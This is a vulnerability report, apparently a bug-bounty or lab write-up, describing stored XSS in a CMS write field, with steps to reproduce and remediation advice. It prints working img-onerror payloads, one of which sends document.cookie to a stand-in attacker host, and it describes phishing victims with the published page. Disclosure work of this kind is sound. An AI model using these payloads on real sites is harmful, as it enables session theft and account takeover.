## Title
Authenticated Stored XSS in CMS Write Section via Raw HTML Input Allows Arbitrary JavaScript Execution

## OWASP - Vulnerability
OWASP Top 10 2025 - A05 Injection

## Description
A Stored Cross-Site Scripting (`XSS`) vulnerability exists in the write section of the CMS application at `https://cms.pwnedbox.site/`. Most input fields are masked in the source code, but one field renders its value as raw HTML without context-aware output encoding. An authenticated user can store a mixed-case `<ImG>` tag with an onerror handler, which executes arbitrary JavaScript whenever the content is viewed.

## Vulnerable Endpoint
`https://cms.pwnedbox.site/`

## Payload Used
```
  cybrnoob'"<><ImG srC=X onerror=alert(1)>
  cybrnoob'"<><ImG srC=X onerror=\u0061lert(1)>
  cybrnoob'"<><ImG srC=X onerror=\u0066etch('https://attacker.tld/steal?c='+document.cookie)>
```
## POC / Steps to Reproduce
1. Create an account at the `https://cms.pwnedbox.site/`.
    <img width="1920" height="1080" alt="SCR-20261130-bqly" src="https://github.com/user-attachments/assets/1b02be4a-0cf2-4b18-a946-e9a9d1e11be5" />

2. Proceed to the `Write` section and inspect which field reflects the input in source code.
   - Here it can be seen that all input is masked as this is a CMS application.
    <img width="960" height="540" alt="SCR-20261130-bqwd" src="https://github.com/user-attachments/assets/b400330e-0cbf-406d-bead-bae1870cdfa6" />
    <img width="960" height="540" alt="SCR-20261130-brjl" src="https://github.com/user-attachments/assets/2dc8d529-664d-48f6-b0ac-28e8874bf69c" />

3. Input a payload and see if it reflected on a trial and error basis since source code reflection cannot be ascertained.
    - Here we see that the payload with `<script>alert(1)</script>` in the second text box is reflexted but masked in the source code.
    - Here the payload ` cybrnoob'"<><ImG srC=X onerror=alert(1)>` reflects in the `<>` section which allows Raw HTML to be input.
    <img width="960" height="540" alt="SCR-20261130-bryi" src="https://github.com/user-attachments/assets/0679ef84-511f-4f9e-9192-de395b2e8c49" />
    <img width="960" height="540" alt="SCR-20261130-bsmb" src="https://github.com/user-attachments/assets/19515635-5612-4674-a37a-5768e222434a" />
    
4. Save and publish the content, then view the published page as another user. The stored payload executes in the CMS origin whenever the content is rendered.

5. Deliver the published page URL to a victim via phishing, malicious link, or social engineering; upon opening the link, the payload executes in the victim's browser origin without any user interaction beyond clicking the link.

## Impact / Risk
1. An attacker can steal session cookies and impersonate any user who views the stored content.
2. Malicious script can display fake login forms, steal credentials, or perform administrative actions in the CMS origin.
3. The script can redirect users, alter page content, or perform actions on their behalf.

## Recommendation
1. Never trust any user input. Treat all parameters as untrusted.
2. Sanitize the input and remove HTML tags server-side instead of relying on a case-sensitive blocklist.
3. Apply context-aware HTML encoding on output so reflected input is rendered as text and never as executable markup.
4. For inline scripts, use JSON encoding plus HTML-safe escaping of <, >, &, ', and ".
5. Use a vetted encoding library, add a restrictive Content Security Policy, and set HttpOnly and SameSite on session cookies as defense in depth.
